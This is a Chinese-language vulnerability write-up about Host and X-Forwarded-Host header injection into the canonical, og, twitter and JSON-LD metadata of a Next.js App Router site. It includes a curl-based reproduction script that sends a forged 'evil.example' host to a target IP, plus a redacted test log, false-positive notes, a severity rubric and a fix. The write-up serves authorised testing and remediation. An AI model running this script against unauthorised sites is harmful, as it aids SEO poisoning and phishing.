# Next.js App Router：Host / X-Forwarded-Host → 页面元数据注入

## 1. 结论

Next.js 14.2.35 App Router 站（`X-Powered-By: Next.js`，SSR 页面带 canonical/og/twitter/JSON-LD）
在生成页面元数据时直接采用请求的 `Host`（以及优先级更高的 `X-Forwarded-Host`）作为站点基址，
未做白名单校验，因此可让任意域名出现在：

- `<link rel="canonical" href="https://<攻击者域名>/…">`
- `<meta property="og:url" content="https://<攻击者域名>/…">`
- `<meta name="twitter:image" content="https://<攻击者域名>/…">`
- JSON-LD 的 `"url": "https://<攻击者域名>/…"`

影响上限：SEO 投毒、搜索结果/社交预览指向攻击者域名、为钓鱼链接提供可信外观。
**默认不构成开放重定向，也未被共享缓存**（见 §4 反证），因此定级 low。

## 2. 复现脚本

```bash
#!/usr/bin/env bash
# 用法: ./nextjs_host_metadata_injection.sh <TARGET_IP> <REAL_HOST>
set -u
IP="${1:?target ip}"; HOST="${2:?real host}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(curl -sk --noproxy '*' --http1.1 -A "$UA" --max-time 20)

echo "== [0] 基线（真实 Host）"
"${C[@]}" -H "Host: $HOST" "https://$IP/" -o base.html
grep -oE '<link rel="canonical" href="[^"]+"' base.html
grep -oE 'property="og:url" content="[^"]+"' base.html

echo "== [1] Host 注入"
"${C[@]}" -H 'Host: evil.example' "https://$IP/" -o evil.html
echo -n "命中 evil.example 次数: "; grep -c 'evil\.example' evil.html
grep -oE 'https://evil\.example[^"]*' evil.html | head

echo "== [2] X-Forwarded-Host 注入"
"${C[@]}" -H "Host: $HOST" -H 'X-Forwarded-Host: evil.example' "https://$IP/" -o xfh.html
echo -n "命中 evil.example 次数: "; grep -c 'evil\.example' xfh.html

echo "== [3] 反证：重定向是否绝对地址"
"${C[@]}" --path-as-is -D - -o /dev/null -H 'Host: evil.example' "https://$IP/search/" | grep -Ei '^HTTP|^location|^refresh'
"${C[@]}" --path-as-is -D - -o /dev/null -H 'Host: evil.example' "https://$IP//evil.example/" | grep -Ei '^HTTP|^location|^refresh'

echo "== [4] 反证：是否可被共享缓存"
"${C[@]}" -D - -o /dev/null -H 'Host: evil.example' "https://$IP/" | grep -Ei '^cache-control|^cf-cache-status|^x-cache'
```

## 3. 判据

| 观察 | 判定 |
|---|---|
| 基线页面含 `canonical/og:url` 且主机名 = 真实 Host | 站点确实走元数据渲染路径 |
| `Host: evil.example` → 200，响应体 ≥3 处出现 `https://evil.example` | 注入成立（元数据注入） |
| `X-Forwarded-Host: evil.example`（Host 固定真实值）→ 同样命中 | 即使前置代理锁 Host 也可注入 |
| 308 的 `location` 为相对 `/search` | **不是**开放重定向 |
| `Cache-Control: private,no-store` | **不是**缓存投毒 |

## 4. 实测记录（脱敏）

- 目标：`<TARGET_IP>:443`，SNI/证书 `<REAL_HOST>`，`X-Powered-By: Next.js`，页面 `Content-Length` 311199。
- 基线：`Host: <REAL_HOST>` → canonical/og:url = `https://<REAL_HOST>/…`。
- `Host: evil.example` → HTTP 200，canonical / og:url / twitter:image / JSON-LD url 均为 `https://evil.example/…`。
- `Host: <REAL_HOST>` + `X-Forwarded-Host: evil.example` → 200，响应体 3 处 `evil.example`（XFH 优先于 Host）。
- `GET /search/` + `Host: evil.example` → `308 Permanent Redirect`、`location: /search`、`Refresh: 0;url=/search`。
- `GET //evil.example/` + `Host: evil.example` → `308`、`location: /evil.example/`。
- 结论：Host 头被应用层信任并写入页面元数据（成立）；重定向为相对地址、响应 `Cache-Control: private,no-store`（不升级）。

## 5. 失败/误判常见原因

1. **没加 `--noproxy '*'`**：本机 Clash/fake-ip/mitm 代理会按 Host 分流，返回代理自己的页面 → 最常见的假阳性/假阴性来源。
2. 直连 IP 时未显式 `-H 'Host: …'`：curl 会用 URL 中的 IP 当 Host，等于没测。
3. 目标已设置 `metadataBase`（绝对 URL 常量）或网关强制重写 Host → 注入不成立（属已修复）。
4. 前置 CDN 会覆盖/剥离 `X-Forwarded-Host`：Host 与 XFH 两条路都要试，且注意谁优先。
5. HTTP/2 下 `:authority` 可能被中间层规范化：应用层判定优先用 `--http1.1`。
6. 只看状态码不看正文：本类问题永远返回 200，必须 grep 响应体里的域名。

## 6. 定级口径

- 仅元数据被注入 → **low**（SEO 投毒 / 钓鱼链接制造）。
- 若同一 Host 注入点还能产出绝对地址 `Location` → 升级为开放重定向。
- 若该响应可被共享缓存并回放给他人 → 才可升级为缓存投毒。

## 7. 修复建议

在根布局设置 `metadataBase: new URL('https://<固定域名>')`（或在生成 URL 时使用固定配置而非 `headers()` 里的 host），
并在网关层对 `Host` / `X-Forwarded-Host` 做白名单校验。